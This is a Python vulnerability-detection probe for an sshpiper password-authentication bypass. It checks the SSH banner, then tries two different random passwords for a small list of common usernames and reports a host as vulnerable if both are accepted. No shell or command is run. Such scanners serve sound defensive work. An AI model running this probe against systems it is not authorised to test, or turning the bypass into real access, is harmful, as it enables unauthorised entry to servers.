"""Read-only SSH password-authentication differential for sshpiper (CVE-2026-160651).

sshpiper before 1.6.4 routes a downstream SSH login to an upstream host.  In
the ``yaml`` and ``kubernetes`` plugins, ``TestPassword()`` returned true
whenever the ``from`` entry had no ``authorized_keys`` / ``htpasswd`` verifier,
without distinguishing a legitimate password *passthrough* (no plugin-managed
upstream credential, so the upstream sshd verifies the client's password) from
a pipe that authenticates to the upstream with a plugin-managed private key,
password secret, or ``kubectl exec`` bridge.  In the latter configuration any
password authenticates the downstream login and the proxy then connects to the
upstream with the stored credential.

The probe is behavioural and read-only.  It first requires the sshpiper server
banner (``SSH-2.0-SSHPiper``), then for a bounded list of usernames sends two
*different* random passwords over two separate SSH connections.  A legitimate
passthrough forwards each random password to the upstream sshd, which rejects
both; a fixed 1.6.4 build does not offer password authentication for a
plugin-managed pipe without a verifier.  Only a server that accepts both random
passwords is reported: the proxy cannot be forwarding either password, so the
two successes together demonstrate that it authenticated with a stored
credential.  No SSH channel is opened, no command is executed, and no session
data is read after authentication.
"""

from __future__ import annotations

import dataclasses
import functools
import logging
import secrets
import socket
import time

import paramiko

logger = logging.getLogger(__name__)

BANNER_TIMEOUT_SECONDS = 5.0
DEFAULT_TIMEOUT_SECONDS = 6.0
DEFAULT_DEADLINE_SECONDS = 45.0
INTER_USER_DELAY_SECONDS = 1.0
BANNER_SIZE = 1024

# A catch-all ``from.username: ".*"`` matches any name, so a random service-like
# name exercises that configuration first.  The remaining names are common
# bastion accounts; a deployment with a custom specific username is a recorded
# false negative rather than a reason to probe an unbounded wordlist.
FIXED_CANDIDATE_USERNAMES = (
    "root",
    "admin",
    "ubuntu",
    "user",
    "git",
    "test",
    "hello",
    "alice",
)


@dataclasses.dataclass
class ProbeResult:
    """Outcome of the sshpiper password differential against one target."""

    vulnerable: bool
    username: str | None = None
    first_accepted: bool = False
    second_accepted: bool = False
    detail: str | None = None


@functools.lru_cache(maxsize=256)
def _read_banner_uncached(host: str, port: int, timeout: float) -> str:
    """Read one SSH identification string; failures are raised, not cached."""
    deadline = time.monotonic() + timeout
    remaining = deadline - time.monotonic()
    if remaining <= 0:
        raise TimeoutError("banner deadline exhausted")
    with socket.create_connection((host, port), timeout=remaining) as sock:
        data = b""
        while len(data) < BANNER_SIZE:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            sock.settimeout(remaining)
            chunk = sock.recv(min(BANNER_SIZE - len(data), 1024))
            if not chunk:
                break
            data += chunk
            if b"\n" in data:
                break
        return data.decode(errors="ignore").strip()


def read_banner(host: str, port: int, timeout: float = BANNER_TIMEOUT_SECONDS) -> str:
    """Return the SSH identification string, or an empty string on failure.

    TCP is a byte stream: read until the CR/LF terminator, EOF or the banner
    budget so a banner split across packets is reassembled, not truncated.
    Successful reads are cached so ``accept`` and ``check`` share one exchange;
    failures are not cached.
    """
    try:
        return _read_banner_uncached(host, port, timeout)
    except (OSError, TimeoutError, UnicodeError) as error:
        logger.debug("Could not read SSH banner from %s:%s: %s", host, port, error)
        return ""


def is_sshpiper(banner: str) -> bool:
    """Return True only for the sshpiper SSH server identification string."""
    return banner.startswith("SSH-2.0-SSHPiper")


def _random_password() -> str:
    return secrets.token_urlsafe(18)


def _remaining(deadline: float) -> float:
    """Return the positive time left before an absolute monotonic deadline."""
    return max(0.0, deadline - time.monotonic())


def _open_transport(host: str, port: int, deadline: float) -> paramiko.Transport | None:
    sock: socket.socket | None = None
    transport: paramiko.Transport | None = None
    try:
        remaining = _remaining(deadline)
        if remaining <= 0:
            return None
        sock = socket.create_connection((host, port), timeout=remaining)
        transport = paramiko.Transport(sock)
        transport.banner_timeout = _remaining(deadline)
        transport.start_client(timeout=_remaining(deadline))
        return transport
    except (paramiko.SSHException, OSError, EOFError, UnicodeError) as error:
        logger.debug("SSH connection to %s:%s failed: %s", host, port, error)
        closeable = transport if transport is not None else sock
        if closeable is not None:
            try:
                closeable.close()
            except (paramiko.SSHException, OSError, EOFError):
                pass
        return None


@dataclasses.dataclass
class Attempt:
    """One fresh-connection password attempt.

    ``opened`` distinguishes a host-level connection failure from an
    authentication-phase error; the probe stops the candidate loop on the
    former because every remaining username would fail identically.
    """

    opened: bool
    accepted: bool | None


def _auth_once(
    host: str, port: int, username: str, password: str, deadline: float
) -> Attempt:
    """One password attempt on a fresh connection within one absolute budget."""
    transport = _open_transport(host, port, deadline)
    if transport is None:
        return Attempt(opened=False, accepted=None)
    try:
        remaining = _remaining(deadline)
        if remaining <= 0:
            return Attempt(opened=True, accepted=None)
        transport.auth_timeout = remaining
        transport.auth_password(username, password)
        return Attempt(opened=True, accepted=bool(transport.is_authenticated()))
    except paramiko.AuthenticationException:
        return Attempt(opened=True, accepted=False)
    except (paramiko.SSHException, OSError, EOFError) as error:
        logger.debug(
            "SSH authentication attempt for %s@%s:%s failed: %s",
            username,
            host,
            port,
            error,
        )
        return Attempt(opened=True, accepted=None)
    finally:
        try:
            transport.close()
        except (paramiko.SSHException, OSError, EOFError):
            pass


def confirm_password_bypass(
    host: str,
    port: int,
    usernames: tuple[str, ...] | None = None,
    *,
    timeout: float = DEFAULT_TIMEOUT_SECONDS,
    deadline: float = DEFAULT_DEADLINE_SECONDS,
) -> ProbeResult:
    """Confirm the sshpiper arbitrary-password bypass with two distinct passwords."""
    started = time.monotonic()
    overall_deadline = started + deadline
    candidates = (
        ("svc" + secrets.token_hex(4),) + FIXED_CANDIDATE_USERNAMES
        if usernames is None
        else usernames
    )
    for index, username in enumerate(candidates):
        if index > 0:
            time.sleep(
                min(
                    INTER_USER_DELAY_SECONDS,
                    max(0.0, overall_deadline - time.monotonic()),
                )
            )
        remaining = overall_deadline - time.monotonic()
        if remaining <= 0:
            logger.debug("sshpiper probe deadline reached before %s", username)
            break
        first_deadline = min(time.monotonic() + timeout, overall_deadline)
        first = _auth_once(host, port, username, _random_password(), first_deadline)
        if first.opened is False:
            logger.debug("SSH transport to %s:%s could not be opened", host, port)
            break
        if first.accepted is not True:
            continue
        remaining = overall_deadline - time.monotonic()
        if remaining <= 0:
            break
        second_deadline = min(time.monotonic() + timeout, overall_deadline)
        second = _auth_once(host, port, username, _random_password(), second_deadline)
        if second.opened is False:
            break
        if second.accepted is True:
            return ProbeResult(
                vulnerable=True,
                username=username,
                first_accepted=True,
                second_accepted=True,
                detail=(
                    f"The sshpiper service accepted two different random passwords "
                    f"for downstream user '{username}' on two separate SSH "
                    "connections. Since the proxy cannot be forwarding either "
                    "password to an upstream server, it authenticated upstream "
                    "with its stored plugin-managed credential, confirming the "
                    "pre-1.6.4 YAML/Kubernetes password-test bypass."
                ),
            )
        logger.debug(
            "First password accepted for %s but the second attempt was %s; "
            "not reporting.",
            username,
            second.accepted,
        )
    return ProbeResult(vulnerable=False)
